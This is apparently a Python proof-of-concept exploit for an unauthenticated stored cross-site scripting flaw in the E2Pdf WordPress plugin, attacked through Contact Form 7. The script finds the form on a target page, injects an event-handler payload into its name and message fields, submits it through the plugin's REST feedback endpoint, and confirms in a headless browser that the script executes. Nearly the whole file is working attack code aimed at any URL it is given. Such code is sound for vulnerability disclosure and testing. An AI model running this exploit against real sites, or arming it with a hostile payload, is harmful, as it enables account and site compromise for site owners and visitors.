#!/usr/bin/env python3
import argparse
import re
import sys
import urllib.parse

import requests
from bs4 import BeautifulSoup


DEFAULT_PAYLOAD = "&lt;img src=x onerror=alert(1)&gt;"
MARKER = "__e2pdf_xss"


def log(msg):
    print(f"[*] {msg}")


def good(msg):
    print(f"[+] {msg}")


def bad(msg):
    print(f"[-] {msg}")


def find_cf7_form(soup):
    for form in soup.find_all("form"):
        classes = form.get("class") or []
        if "wpcf7-form" in classes:
            return form
        if form.find("input", {"name": "_wpcf7"}):
            return form
    return None


def choose_value(tag, name, payload):
    """
    Pick a value for a form field. Hidden fields are kept as-is.
    The payload is inserted into name-like text fields.
    """
    tag_name = tag.name.lower()
    input_type = (tag.get("type") or "").lower()
    lname = name.lower()

    if input_type in ("submit", "button", "file", "image", "reset"):
        return None

    if input_type == "hidden":
        return tag.get("value", "")

    if input_type in ("checkbox", "radio"):
        # Include checked/required fields and acceptance checkboxes.
        if tag.has_attr("checked") or tag.has_attr("required") or "accept" in lname:
            return tag.get("value", "1")
        return None

    if tag_name == "select":
        options = tag.find_all("option")
        for option in options:
            value = option.get("value")
            if value not in (None, "", "-1"):
                return value
        if options:
            return options[0].get("value", options[0].get_text(strip=True))
        return ""

    if tag_name == "textarea":
        return payload if ("message" in lname or "name" in lname) else "E2Pdf PoC"

    # input
    if input_type == "email" or "email" in lname:
        return "attacker@example.com"
    if "name" in lname:
        return payload
    if "subject" in lname:
        return "E2Pdf PoC"
    if "message" in lname:
        return "E2Pdf PoC"
    if input_type == "tel" or "phone" in lname:
        return "1234567890"
    if input_type == "url":
        return "http://example.com"
    if input_type == "number":
        return "1"
    if input_type == "date":
        return "2026-01-01"
    return "PoC"


def collect_fields(form, payload):
    fields = []
    for tag in form.find_all(["input", "textarea", "select"]):
        name = tag.get("name")
        if not name:
            continue
        value = choose_value(tag, name, payload)
        if value is not None:
            fields.append((name, value))
    return fields


def extract_viewer_url(message, page_url):
    soup = BeautifulSoup(message or "", "html.parser")
    for iframe in soup.find_all("iframe"):
        src = iframe.get("src")
        if src:
            return urllib.parse.urljoin(page_url, src)

    match = re.search(
        r"https?://[^\"'\s<>]+viewer\.html\?[^\"'\s<>]+",
        message or "",
    )
    if match:
        return urllib.parse.urljoin(page_url, match.group(0))

    match = re.search(
        r"(?:https?://[^\"'\s<>]+)?/?(?:\?|&)page=e2pdf-download&[^\"'\s<>]+",
        message or "",
    )
    if match:
        return urllib.parse.urljoin(page_url, match.group(0))

    return None


def browser_check(viewer_url, timeout_ms=15000):
    try:
        from playwright.sync_api import sync_playwright
    except ImportError:
        bad("Playwright is not installed; skipping browser execution check.")
        log(f"Open this URL manually to verify: {viewer_url}")
        return None

    try:
        with sync_playwright() as p:
            browser = p.chromium.launch(headless=True)
            page = browser.new_page()
            dialogs = []

            def on_dialog(dialog):
                dialogs.append(dialog.message)
                dialog.dismiss()

            page.on("dialog", on_dialog)
            page.goto(viewer_url, wait_until="domcontentloaded", timeout=timeout_ms)
            page.wait_for_timeout(3000)
            flag = page.evaluate("() => window.__e2pdf_xss === 1")
            title = page.title()
            error_html = page.evaluate(
                "() => { const e = document.getElementById('e2pdfViewerLoadError');"
                " return e ? e.innerHTML : null; }"
            )
            browser.close()
            return flag, title, error_html, dialogs
    except Exception as exc:
        bad(f"Browser check failed: {exc}")
        log(f"Open this URL manually to verify: {viewer_url}")
        return None


def main():
    parser = argparse.ArgumentParser(
        description="E2Pdf CF7 stored XSS PoC (unauthenticated)"
    )
    parser.add_argument(
        "--url",
        required=True,
        help="URL of the page containing the Contact Form 7 form",
    )
    parser.add_argument(
        "--payload",
        default=DEFAULT_PAYLOAD,
        help="Entity-encoded XSS payload (default: <img onerror=alert(1)>)",
    )
    parser.add_argument(
        "--timeout",
        type=int,
        default=20,
        help="HTTP timeout in seconds (default: 20)",
    )
    parser.add_argument(
        "--browser",
        action="store_true",
        help="Run Playwright browser verification (default: off)",
    )
    args = parser.parse_args()

    page_url = args.url
    session = requests.Session()
    session.headers.update(
        {
            "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) E2Pdf-PoC/1.0",
            "Accept": "text/html,application/xhtml+xml,application/json;q=0.9,*/*;q=0.8",
        }
    )

    log(f"Fetching form page: {page_url}")
    try:
        page_resp = session.get(page_url, timeout=args.timeout)
    except requests.RequestException as exc:
        bad(f"Could not fetch page: {exc}")
        return 1

    if page_resp.status_code != 200:
        bad(f"Page returned HTTP {page_resp.status_code}")
        return 1

    soup = BeautifulSoup(page_resp.text, "html.parser")
    form = find_cf7_form(soup)
    if not form:
        bad("No Contact Form 7 form found on this page.")
        return 1

    form_id_input = form.find("input", {"name": "_wpcf7"})
    if not form_id_input:
        bad("CF7 form ID (_wpcf7) not found.")
        return 1
    form_id = form_id_input.get("value")
    log(f"Found Contact Form 7 form ID: {form_id}")

    fields = collect_fields(form, args.payload)
    if not fields:
        bad("Could not collect any form fields.")
        return 1

    rest_link = soup.find("link", rel="https://api.w.org/")
    if rest_link and rest_link.get("href"):
        rest_root = rest_link["href"]
    else:
        rest_root = urllib.parse.urljoin(page_url, "/wp-json/")
    if not rest_root.endswith("/"):
        rest_root += "/"

    feedback_url = urllib.parse.urljoin(
        rest_root, f"contact-form-7/v1/contact-forms/{form_id}/feedback"
    )
    log(f"Submitting payload to: {feedback_url}")

    headers = {
        "Referer": page_url,
        "Origin": "{0.scheme}://{0.netloc}".format(
            urllib.parse.urlparse(page_url)
        ),
    }
    multipart = [(name, (None, value)) for name, value in fields]

    try:
        resp = session.post(
            feedback_url,
            files=multipart,
            headers=headers,
            timeout=args.timeout,
        )
    except requests.RequestException as exc:
        bad(f"Submission failed: {exc}")
        return 1

    log(f"Submission HTTP status: {resp.status_code}")
    try:
        data = resp.json()
    except ValueError:
        bad("Response is not JSON:")
        print(resp.text[:1000])
        return 1

    status = data.get("status", "")
    message = data.get("message", "")
    log(f"CF7 status: {status}")
    if message:
        log(f"CF7 message: {BeautifulSoup(message, 'html.parser').get_text(' ', strip=True)[:300]}")

    if status != "mail_sent":
        bad(
            "CF7 did not return mail_sent. On a real target, check that mail "
            "delivery works and that the success message contains the E2Pdf "
            "shortcode."
        )
        invalid = data.get("invalid_fields")
        if invalid:
            print(json_dumps(invalid))
        return 1

    viewer_url = extract_viewer_url(message, page_url)
    if not viewer_url:
        bad("No E2Pdf viewer URL found in the success message.")
        log("Make sure the CF7 success message contains [e2pdf-view id=\"...\"],")
        log("and the E2Pdf template has the vulnerable Global Action configured.")
        return 1

    good(f"Viewer URL: {viewer_url}")

    parsed = urllib.parse.urlparse(viewer_url)
    query = urllib.parse.parse_qs(parsed.query)
    download_url = query.get("file", [None])[0]
    if download_url:
        log(f"E2Pdf download URL: {download_url}")
        try:
            probe = session.get(
                download_url,
                headers={
                    "X-E2PDF-REQUEST": "true",
                    "Referer": page_url,
                },
                timeout=args.timeout,
            )
            log(f"JSON branch HTTP status: {probe.status_code}")
            body = probe.text
            print(body[:1000])
            if MARKER in body or "onerror" in body.lower():
                good("Raw event-handler payload returned in JSON (server-side sink confirmed).")
            else:
                bad("The JSON response did not contain a raw event-handler payload.")
        except requests.RequestException as exc:
            bad(f"Could not probe the download URL: {exc}")

    if not args.browser:
        log("Browser verification skipped by default. Use --browser to enable it.")
        return 0

    log("Opening viewer in headless Chromium...")
    result = browser_check(viewer_url)
    if result:
        flag, title, error_html, dialogs = result
        log(f"Viewer title: {title}")
        log(f"Viewer error HTML: {error_html}")
        if dialogs:
            log(f"Viewer dialog(s): {dialogs}")
        if flag or "E2PDF-XSS" in title or dialogs:
            good("XSS EXECUTED: alert/marker detected in the viewer.")
            good("Stored XSS confirmed on the target.")
            return 0
        bad("Viewer loaded, but no JavaScript execution marker was detected.")
        return 1

    return 0


def json_dumps(value):
    import json

    return json.dumps(value, indent=2)


if __name__ == "__main__":
    sys.exit(main())
